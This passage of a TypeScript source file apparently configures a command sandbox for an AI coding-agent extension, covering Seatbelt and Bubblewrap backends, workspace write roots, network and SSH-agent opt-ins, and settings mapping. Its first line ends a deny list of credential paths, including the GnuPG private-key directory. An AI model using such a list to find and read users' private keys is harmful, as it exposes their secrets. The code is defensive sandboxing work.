		`${canonicalHome}/.gnupg/private-keys-v1.d`,
	]
	// Production semantics: only emit denypaths that EXIST. The Seatbelt
	// backend's canonicalizeSandboxRoot uses realpathSync which fails
	// fail-closed on ENOENT; emitting a non-existent path would fail
	// the sandbox preparation for every dev who has only `id_ed25519`
	// (no `id_ecdsa`, `id_ecdsa_sk`, etc.). Filter to existing paths.
	return candidates.filter((p) => {
		try {
			return existsSync(p)
		} catch {
			return false
		}
	})
}

/**
 * Production default resolver for the ClineMM VS Code extension.
 *
 * ACT-CLINEMM-SEATBELT-DEFAULT-ON01 (CORRECTION02): the VS Code-side
 * selector (`resolveExperimentalSandboxMode`) is the SOLE authority
 * for whether Seatbelt is the active mode. Once that selector chose
 * `"seatbelt-experimental"` (which is now the secure default on
 * darwin when the env var is unset / empty / "seatbelt"), the
 * resolver EXPLICITLY supplies the opt-in argument to the dispatcher
 * — it does NOT consult the shared SDK helper
 * `readExperimentalSandboxOptIn()`, which intentionally preserves
 * its historical opt-in-only semantics for non-VS-Code consumers
 * (CLI, JetBrains, SDK embeddings, non-darwin hosts).
 *
 * Returning a Seatbelt backend in this resolver never falls back to
 * classic execution; the executor takes the prepared invocation as
 * the only authoritative source. The shared SDK helper is therefore
 * not on the hot path for the VS Code extension.
 *
 * Returns the Seatbelt backend iff:
 *   1. mode === "seatbelt-experimental" (the only mode that ever
 *      reaches this resolver, since `resolveExperimentalSandboxMode`
 *      is the single upstream caller in `CommandJobManager.start`)
 *   2. Seatbelt substrate is available (cached availability probe
 *      inside `getSandboxBackend`)
 *
 * Returns `undefined` otherwise. Never throws.
 */
export const defaultSandboxBackendResolver: SandboxBackendResolver = async (mode) => {
	if (mode === "disabled") {
		// The VS Code selector returned undefined (classic path).
		// No backend; the executor takes the legacy path.
		return undefined
	}
	if (mode === "seatbelt-experimental") {
		// ACT-CLINEMM-SEATBELT-DEFAULT-ON01 CORRECTION02: the VS Code
		// selector chose Seatbelt. Authorize the backend explicitly by
		// passing the opt-in argument directly, NOT via the shared SDK
		// helper (which keeps historical opt-in-only semantics for CLI /
		// JetBrains / SDK embeddings).
		return await getSandboxBackend(mode, { mode: "seatbelt-experimental" })
	}
	// ACT-CLINEMM-AA-04-03-LINUX-BUBBLEWRAP-CONTAINMENT-BACKEND-01:
	// the selector chose the Linux Bubblewrap backend. Same explicit
	// opt-in projection as Seatbelt; the dispatcher still gates on real
	// launch readiness and returns `undefined` when the substrate is not
	// established — which the executor treats as fail-closed.
	if (mode === "bubblewrap-experimental") {
		return await getSandboxBackend(mode, { mode: "bubblewrap-experimental" })
	}
	// Unknown mode (defensive). Never reached today, but guard against
	// a future selector expansion.
	return undefined
}

/**
 * Build a Wave-1 experimental capability.
 *
 * ACT-CLINEMM-SAFE-YOLO-WORKSPACE-WRITE01:
 *   The trust boundary is the set of active workspace roots. The user
 *   (the dogfooder) opened this repository in their editor; everything
 *   recursively under it (including `.factory/...`, `.git/...`, etc.)
 *   is intended to be readable AND writable by the agent.
 *
 *   Seatbelt role of each field:
 *     readonlyRoots  → (deny file-write* (subpath X)) emitted AFTER
 *                      the write-allow rule. last-rule-wins: a root
 *                      in `readonlyRoots` becomes write-DENIED.
 *     writableRoots  → (allow file-write* (subpath X)) appended.
 *                      Reads are already granted by the broad
 *                      (allow file-read*) in buildReadRule().
 *
 *   Consequence: a root that lives in BOTH lists ends up write-DENIED
 *   (the deny wins). To grant workspace writes, this builder must NOT
 *   place the workspace into `readonlyRoots`; placing it in
 *   `writableRoots` is the minimal-correct representation.
 *
 *   Reads under the workspace come from the broad `(allow file-read*)`
 *   rule (buildReadRule) regardless of which list owns the root.
 *   Sensitive reads (CURATED_CREDENTIAL_SET_V1) are still DENIED via
 *   `denyReadSubpaths` because the deny-rule is emitted after the
 *   broad allow (last-rule-wins).
 *
 *   What this does NOT widen:
 *     - $HOME, parent paths, the workspace parent, and `/` are never
 *       added unless the caller explicitly names them. This builder
 *       is opaque: it forwards `input.workspaceRoots` verbatim into
 *       `writableRoots` (Phase-5 W2 invariant).
 *     - The credential deny list is independent and unchanged.
 *     - The network policy is unchanged (opt-in honored, "deny"
 *       default remains).
 *     - The environment mode is unchanged.
 *
 * Returns a fresh capability object on every call; safe to mutate.
 *
 * @param cwd canonical cwd for the command (must exist on the host)
 * @param workspaceRoots canonical absolute paths that the host has
 *                       pre-trusted as the active workspace boundary.
 *                       Each is added to `writableRoots` so the
 *                       Seatbelt kernel permits mkdir / write /
 *                       truncate / rename / unlink / rmdir etc.
 *                       recursively under it (see
 *                       seatbelt-profile.ts buildWriteRule).
 */
/**
 * ACT-CLINEMM-AA-05-30-C2-C1 — HOST-MANAGED SESSION EVIDENCE NAMESPACE
 * RESERVATION ON THE ORDINARY COMMAND ROUTE.
 *
 * The AA-05-30-C2 reservation contract says the host-managed session evidence
 * NAMESPACE is reserved: a lawfully authorised encompassing task root cannot
 * widen ordinary mutation authority into it. The editor boundary
 * (`evaluateEditMutationScope`) enforces that; this protection-selection
 * boundary did not consult it at all, so the same host-accepted encompassing
 * root conferred recursive write authority over the store (W1-A RED).
 *
 * The repair reuses ONLY incumbent mechanisms:
 *   - the SAME host namespace identity the identity boundary places the store
 *     in (`resolveSessionDataDir()`, canonicalized by the incumbent
 *     `resolveRealPath`);
 *   - the SAME restriction composition the profile generator already honours —
 *     a `readonlyRoots` entry emits `(deny file-write* (subpath X))` LAST, so
 *     Seatbelt's last-match-wins makes the deny authoritative over any
 *     overlapping writable root.
 *
 * It withholds ONLY the host namespace, and ONLY when a granted writable root
 * would otherwise confer authority over it: a workspace that does not contain
 * the namespace gets byte-identical policy to before (T4 conservation), ordinary
 * project destinations stay writable, and no filename/suffix policy is added.
 * Reservation is a NAMESPACE property, not a live-grant property: it does not
 * depend on any observation grant being alive.
 */
function reservedHostSessionEvidenceRoots(writableRoots: readonly string[]): readonly string[] {
	const canonicalNamespace = resolveRealPath(resolveSessionDataDir())
	if (canonicalNamespace === null) return []
	for (const root of writableRoots) {
		const canonicalRoot = resolveRealPath(root) ?? root
		if (canonicalRoot === canonicalNamespace) return [canonicalNamespace]
		// A granted root that CONTAINS the namespace would confer authority over it.
		const namespaceInsideRoot = relative(canonicalRoot, canonicalNamespace)
		if (namespaceInsideRoot.length > 0 && !namespaceInsideRoot.startsWith("..") && !isAbsolute(namespaceInsideRoot)) {
			return [canonicalNamespace]
		}
		// A granted root that IS INSIDE the namespace confers authority over part of
		// the reserved namespace: the whole namespace is withheld so the geometry is
		// covered in BOTH containment directions.
		const rootInsideNamespace = relative(canonicalNamespace, canonicalRoot)
		if (rootInsideNamespace.length > 0 && !rootInsideNamespace.startsWith("..") && !isAbsolute(rootInsideNamespace)) {
			return [canonicalNamespace]
		}
	}
	return []
}

export function buildExperimentalReconCapability(input: {
	readonly cwd: string
	readonly workspaceRoots: readonly string[]
}): CommandCapability
export function buildExperimentalReconCapability(input: {
	readonly cwd: string
	readonly workspaceRoots: readonly string[]
	/**
	 * ACT-CLINEMM-SETTINGS-SANDBOX-CAPABILITIES-IMPLEMENTATION01:
	 * Setting-driven overrides for the two sandbox-capability
	 * selectors. OPTIONAL — when omitted, the legacy env-only path
	 * runs (preserves every existing call site). When the value is a
	 * literal string ("allow" / "deny" / "agent" / "deny"), the
	 * override is authoritative and the env is NOT consulted. When
	 * undefined, the env-only path runs for that capability field.
	 * This honours the recon's env-retirement-plan §7 precedence
	 * rule (persisted value wins; env is fallback) AND the §16
	 * persistence-authoritative invariant (an explicit persisted
	 * deny must not be silently re-enabled by an operator env).
	 */
	readonly networkOverride?: "allow" | "deny" | undefined
	readonly sshAgentOverride?: "agent" | "deny" | undefined
}): CommandCapability
export function buildExperimentalReconCapability(input: {
	readonly cwd: string
	readonly workspaceRoots: readonly string[]
	readonly networkOverride?: "allow" | "deny" | undefined
	readonly sshAgentOverride?: "agent" | "deny" | undefined
}): CommandCapability {
	const networkFromOverride = input.networkOverride
	const sshAgentFromOverride = input.sshAgentOverride
	// For network: a literal override is authoritative; env is
	// consulted only when the override is undefined.
	const network =
		networkFromOverride !== undefined ? networkFromOverride : resolveSafeYoloNetworkOptIn() === "allow" ? "allow" : "deny"
	// For sshAgent: "agent" forces the field on; "deny" forces it off
	// (the existing { mode: "agent" | undefined } discriminator already
	// collapses the "deny" case to omit the field entirely); undefined
	// falls through to the env.
	let sshAgentMode: "agent" | undefined
	if (sshAgentFromOverride === "agent") {
		sshAgentMode = "agent"
	} else if (sshAgentFromOverride === "deny") {
		sshAgentMode = undefined
	} else {
		sshAgentMode = resolveSafeYoloSshAgentOptIn()
	}
	return {
		// ACT-CLINEMM-SAFE-YOLO-WORKSPACE-WRITE01:
		// Workspace roots are NOT placed in readonlyRoots because
		// every readonlyRoot emits a write-deny rule (last-rule-wins)
		// AFTER the write-allow rule, which would silently disable
		// mkdir inside the workspace — exactly the dogfood RED.
		//
		// ACT-CLINEMM-AA-05-30-C2-C1: the HOST-MANAGED SESSION EVIDENCE
		// NAMESPACE is the one exception, and only when a granted writable
		// root would otherwise confer authority over it. See
		// `reservedHostSessionEvidenceRoots`.
		readonlyRoots: [...reservedHostSessionEvidenceRoots(input.workspaceRoots)],
		writableRoots: [...input.workspaceRoots],
		// ACT-CLINEMM-SAFE-YOLO-SENSITIVE-READ-CONFINEMENT01
		// ACT-CLINEMM-SAFE-YOLO-SENSITIVE-READ-CONFINEMENT01-CORRECTION01:
		//
		// Populate denyReadSubpaths with the network-open credential
		// read guard. The helper returns the curated V1 set whenever
		// Seatbelt experimental mode is active AND the Safe-YOLO
		// network opt-in is set, regardless of approval mode / YOLO /
		// session override. The dangerous capability is what triggers
		// the deny list, not the authorization dialog.
		//
		// This is the SOLE production-code change in SRC01. The
		// Seatbelt profile generator already emits
		// `(allow file-read*) + (deny file-read* (subpath X))` per
		// entry; no change to seatbelt-profile.ts, seatbelt-backend.ts,
		// CommandJobManager, or approval/YOLO logic.
		denyReadSubpaths: [
			...resolveSafeYoloSensitiveReadDenials({ networkOverride: network === "allow" ? "allow" : undefined }),
		],
		// ACT-CLINEMM-SAFE-YOLO-SEATBELT-NETWORK-OPEN01: honor the
		// `CLINEMM_SAFE_YOLO_NETWORK=allow` opt-in (or the Settings
		// override, see ACT-CLINEMM-SETTINGS-SANDBOX-CAPABILITIES-
		// IMPLEMENTATION01). Default remains `"deny"` (the conservative
		// network posture). Filesystem policy is unchanged either way.
		network,
		environment: {
			mode: "sanitized",
			// `allow` is a list of env var NAMES the sanitized env
			// is permitted to forward from the parent. The baseline
			// (PATH, LANG, TERM, ...) is enumerated here.
			allow: Object.keys(SAFE_ENVIRONMENT_BASELINE),
		},
		// ACT-CLINEMM-SEATBELT-SSH-AGENT-AUTHORITY-IMPLEMENTATION01:
		// Honor `CLINEMM_SAFE_YOLO_SSH_AGENT=allow`. Default (omit
		// the field) = `mode: "deny"` = no agent authority. The
		// single source of truth for the agent socket path remains
		// `process.env.SSH_AUTH_SOCK` (resolved inside the Seatbelt
		// backend); this field only selects whether the AGENT branch
		// is reachable. See resolveSafeYoloSshAgentOptIn doc above
		// for the activation matrix.
		...(sshAgentMode
			? {
					sshAuthenticationAuthority: { mode: "agent" as const },
				}
			: {}),
		cwd: input.cwd,
	}
}
/**
 * ACT-CLINEMM-SETTINGS-SANDBOX-CAPABILITIES-IMPLEMENTATION01:
 * ACT-CLINEMM-SANDBOX-CAPABILITIES-LIVE-REGRESSION01:
 *
 * Setting-driven capability snapshot. The two persisted toggles
 * (`clinemmSafeYoloAllowNetwork`, `clinemmSafeYoloAllowSshAgent`)
 * bind to the corresponding runtime capability selectors through
 * this snapshot. Each entry has THREE possible values:
 *
 *   - `undefined`  — no persisted opinion (legacy state file or
 *                    never-touched toggle). The env-only path is
 *                    the runtime source of truth.
 *   - `"allow"`    — the persisted network toggle is true (enable
 *                    network egress).
 *   - `"deny"`     — the persisted network toggle is false (force
 *                    deny; persistence is authoritative; env MUST
 *                    NOT re-enable). Same for `"agent"` /
 *                    `"deny"` on the sshAgent field.
 *
 * This three-valued design is the §16 persistence-authoritative
 * invariant: an explicit persisted `false` MUST be honoured even
 * when the operator env says otherwise. Pre-ACT state files (no
 * key) read as `undefined` here and fall through to the env path,
 * which is the MIGRATION_OR_DEFAULT_AUTHORITY_DELTA = 0 invariant.
 *
 * Implementation history note: the LIVE-REGRESSION01 ACT discovered
 * that the original implementation declared `default: false` in
 * state-keys.ts. Combined with `readGlobalStateFromStorage`'s
 * default-injection branch, that caused a legacy state file to
 * hydrate to a CACHED `false` (not `undefined`), which then forced
 * the resolver into `"deny"` and silently disabled network egress
 * for users who had never opened the Settings UI. The schema
 * defaults are now `undefined`, satisfying this three-valued
 * contract through real hydration. See
 * ACT-CLINEMM-SANDBOX-CAPABILITIES-LIVE-REGRESSION01.
 */
export interface SafeYoloCapabilitySnapshot {
	readonly network: "allow" | "deny" | undefined
	readonly sshAgent: "agent" | "deny" | undefined
}

/**
 * Convert the raw, persisted Settings booleans into the
 * runtime-capability snapshot. The mapping follows the
 * three-value contract on {@link SafeYoloCapabilitySnapshot}:
 *
 *   `true`    -> "allow"   / "agent"      (enable capability)
 *   `false`   -> "deny"    / "deny"       (explicit disable;
 *                                          persistence authoritative;
 *                                          env MUST NOT re-enable)
 *   undefined -> undefined                (no opinion; fall through
 *                                          to env; the migration
 *                                          default case)
 *
 * The helper is a PURE function — it does not touch process.env
 * or state — so its output is fully determined by its input.
 * This makes it trivial to test (see
 * sandbox-policy.settings-binding.test.ts) and trivial to
 * ablation-discriminate.
 */
export function resolveSafeYoloCapabilityFromState(persisted: {
	readonly network: boolean | undefined
	readonly sshAgent: boolean | undefined
}): SafeYoloCapabilitySnapshot {
	return {
		network: persisted.network === true ? "allow" : persisted.network === false ? "deny" : undefined,
		sshAgent: persisted.sshAgent === true ? "agent" : persisted.sshAgent === false ? "deny" : undefined,
	}
}
